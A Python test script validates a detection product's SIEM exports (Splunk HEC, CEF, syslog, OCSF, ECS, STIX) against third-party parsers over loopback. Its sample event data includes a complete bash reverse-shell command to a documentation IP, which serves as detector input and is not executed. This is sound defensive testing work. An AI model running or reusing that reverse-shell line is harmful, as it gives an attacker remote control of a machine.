#!/usr/bin/env python3
# SPDX-License-Identifier: LicenseRef-Zyvor-Production-2.0
"""Check Kavach's SIEM exports with third-party tools, on one machine, over loopback.

Starts a Kavach server and Vector (https://vector.dev), feeds Kavach events with awkward characters, then:
  splunk-hec  posted to Vector's splunk_hec source (a real HEC receiver)
  cef         parsed by Vector's parse_cef
  syslog sink received by Vector over UDP and parsed by parse_syslog
  ocsf        validated against OCSF 1.3.0 JSON Schema files you downloaded
  ecs         field names and types checked against elastic/ecs ecs_flat.yml you downloaded
  stix        validated by the OASIS stix2-validator

Needs: pip install stix2-validator jsonschema pyyaml. Nothing leaves the machine. LEEF has no checker here.
See docs/siem-export.md for the download commands.
"""

import argparse
import json
import os
import socket
import subprocess
import sys
import tempfile
import time
import urllib.request

import jsonschema
import yaml
from stix2validator import ValidationOptions, validate_string

TOKEN = "siem-validate-token-0123456789"
NASTY = 'bash -i >& /dev/tcp/198.51.100.7/4444 0>&1 # a|b=c\\d "q" ünï ^tab\there'
failures = []


def check(name, ok, detail=""):
    print(("PASS " if ok else "FAIL ") + name + ("" if ok else ": " + str(detail)[:600]))
    if not ok:
        failures.append(name)


def free_port(kind=socket.SOCK_STREAM):
    with socket.socket(socket.AF_INET, kind) as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def http(method, url, body=None, headers=None):
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    with urllib.request.urlopen(req, timeout=20) as r:
        return r.read().decode()


def wait_for(fn, what):
    for _ in range(100):
        try:
            if fn():
                return
        except OSError:
            pass
        time.sleep(0.2)
    raise SystemExit("timed out waiting for " + what)


def read_lines(path):
    if not os.path.exists(path):
        return []
    with open(path, encoding="utf-8") as f:
        return [json.loads(x) for x in f if x.strip()]


def flat(obj, prefix=""):
    for k, v in obj.items():
        name = prefix + k
        if isinstance(v, dict):
            yield from flat(v, name + ".")
        else:
            yield name, v


def ecs_problems(doc, fields):
    kinds = {"keyword": str, "wildcard": str, "match_only_text": str, "constant_keyword": str,
             "long": int, "date": str, "ip": str, "float": (int, float), "boolean": bool}
    out = []
    for name, value in flat(doc):
        if name == "labels" or name.startswith("labels.") or name.startswith("kavach."):
            continue  # ECS leaves labels and custom namespaces to the producer
        spec = fields.get(name)
        if spec is None:
            out.append("not an ECS field: " + name)
            continue
        want = kinds.get(spec["type"])
        values = value if isinstance(value, list) else [value]
        if "array" in spec.get("normalize", []) and not isinstance(value, list):
            out.append(name + " must be an array")
        if want and not all(isinstance(v, want) for v in values):
            out.append("%s is %s, got %r" % (name, spec["type"], value))
        allowed = {a["name"] for a in spec.get("allowed_values", [])}
        if allowed and not all(v in allowed for v in values):
            out.append("%s value not allowed: %r" % (name, value))
    return out


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--kavach", required=True, help="built kavach binary")
    ap.add_argument("--vector", required=True, help="vector binary")
    ap.add_argument("--ocsf-finding", required=True)
    ap.add_argument("--ocsf-process", required=True)
    ap.add_argument("--ecs", required=True, help="ecs_flat.yml")
    args = ap.parse_args()

    work = tempfile.mkdtemp(prefix="siem-validate-")
    api, hec, cef_in = free_port(), free_port(), free_port()
    syslog = free_port(socket.SOCK_DGRAM)
    out = {k: os.path.join(work, k + ".ndjson") for k in ("hec", "cef", "syslog")}
    sinks = "".join(
        "  %s_out:\n    type: file\n    inputs: [%s]\n    path: %s\n    encoding: {codec: json}\n" % (k, src, out[k])
        for k, src in (("hec", "hec"), ("cef", "cef"), ("syslog", "sys")))
    config = """data_dir: %s
sources:
  hec: {type: splunk_hec, address: "127.0.0.1:%d"}
  cef_in: {type: http_server, address: "127.0.0.1:%d", framing: {method: newline_delimited}, decoding: {codec: bytes}}
  sys_in: {type: socket, mode: udp, address: "127.0.0.1:%d"}
transforms:
  cef: {type: remap, inputs: [cef_in], drop_on_error: true, source: '. = parse_cef!(string!(.message))'}
  sys: {type: remap, inputs: [sys_in], drop_on_error: true, source: '. = parse_syslog!(string!(.message))'}
sinks:
%s""" % (work, hec, cef_in, syslog, sinks)
    cfg = os.path.join(work, "vector.yaml")
    with open(cfg, "w", encoding="utf-8") as f:
        f.write(config)

    env = dict(os.environ, KAVACH_TOKEN=TOKEN, KAVACH_SIEM_SYSLOG="127.0.0.1:%d" % syslog)
    procs = []
    base = "http://127.0.0.1:%d" % api
    auth = {"Authorization": "Bearer " + TOKEN, "Content-Type": "application/json"}
    try:
        procs.append(subprocess.Popen([args.vector, "--quiet", "--config", cfg]))
        procs.append(subprocess.Popen([args.kavach, "-listen", "127.0.0.1:%d" % api, "-state", os.path.join(work, "s", "f.jsonl")],
                                      env=env, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL))
        wait_for(lambda: http("GET", base + "/healthz"), "kavach")
        for port in (hec, cef_in):
            wait_for(lambda p=port: socket.create_connection(("127.0.0.1", p), 1).close() is None, "vector")

        for i, cmd in enumerate([NASTY, NASTY + "\nsecond line"]):
            http("POST", base + "/v1/events", json.dumps({
                "id": "ev%d" % i, "time": "2026-12-01T10:00:0%dZ" % i, "host": "web|01=a", "pid": 40 + i, "ppid": 1,
                "uid": 33, "executable": "/usr/bin/bash", "parent_exe": "/usr/sbin/nginx", "command": cmd}).encode(), auth)
        http("POST", base + "/v1/ioc", json.dumps({"type": "domain", "value": "bad.example", "severity": "high",
                                                   "action": "detect"}).encode(), auth)

        def export(fmt, extra=""):
            return http("GET", base + "/v1/export/findings?format=%s%s" % (fmt, extra), headers=auth).splitlines()

        native = json.loads(http("GET", base + "/v1/findings", headers=auth))
        native = native if isinstance(native, list) else native["findings"]
        by_id = {f["id"]: f for f in native}
        check("findings were raised", len(native) >= 2, native)

        lines = export("splunk-hec")
        http("POST", "http://127.0.0.1:%d/services/collector/event" % hec, "\n".join(lines).encode(),
             {"Authorization": "Splunk local"})
        cef = export("cef")
        http("POST", "http://127.0.0.1:%d/" % cef_in, ("\n".join(cef) + "\n").encode())
        wait_for(lambda: len(read_lines(out["hec"])) >= len(lines) and len(read_lines(out["cef"])) >= len(cef)
                 and len(read_lines(out["syslog"])) >= len(native), "vector output")

        got = read_lines(out["hec"])
        check("splunk-hec: every envelope accepted", len(got) == len(lines) == len(native), (len(got), len(lines)))
        check("splunk-hec: host and sourcetype survive",
              all(g.get("host") == "web|01=a" and g.get("splunk_sourcetype", g.get("sourcetype")) == "kavach:finding" for g in got), got[:1])

        parsed = read_lines(out["cef"])
        check("cef: every line parsed", len(parsed) == len(native), (len(parsed), len(native)))
        for p in parsed:
            f = by_id.get(p.get("externalId"))
            want = f and f["evidence"]["command"]
            check("cef: command round-trips for %s" % p.get("externalId"),
                  f is not None and p.get("cs1") == want and p.get("dvchost") == f["host"], (p.get("cs1"), want))

        check("syslog sink: one datagram per finding", len(read_lines(out["syslog"])) >= len(native), read_lines(out["syslog"])[:1])
        for m in read_lines(out["syslog"])[:len(native)]:
            body = json.loads(m.get("message", "{}"))
            check("syslog sink: JSON body parses (%s)" % body.get("rule.id"), body.get("event.kind") == "alert", m)

        for kind, schema_path in (("findings", args.ocsf_finding), ("events", args.ocsf_process)):
            with open(schema_path, encoding="utf-8") as f:
                schema = json.load(f)
            v = jsonschema.validators.validator_for(schema)(schema)
            errs = []
            for line in export("ocsf", "&kind=" + kind):
                errs += ["%s: %s" % ("/".join(map(str, e.path)), e.message) for e in v.iter_errors(json.loads(line))]
            check("ocsf %s: valid against 1.3.0 schema" % kind, not errs, sorted(set(errs)))

        with open(args.ecs, encoding="utf-8") as f:
            fields = yaml.safe_load(f)
        for kind in ("findings", "events"):
            errs = []
            for line in export("ecs", "&kind=" + kind):
                errs += ecs_problems(json.loads(line), fields)
            check("ecs %s: fields and types match 8.11" % kind, not errs, sorted(set(errs)))

        bundle = http("GET", base + "/v1/export/iocs?format=stix", headers=auth)
        res = validate_string(bundle, ValidationOptions(version="2.1"))
        check("stix: passes stix2-validator", res.is_valid, [str(e) for e in (res.errors or [])])
    finally:
        for p in procs:
            p.terminate()
        for p in procs:
            p.wait(timeout=20)
    print("work directory:", work)
    sys.exit(1 if failures else 0)


if __name__ == "__main__":
    main()
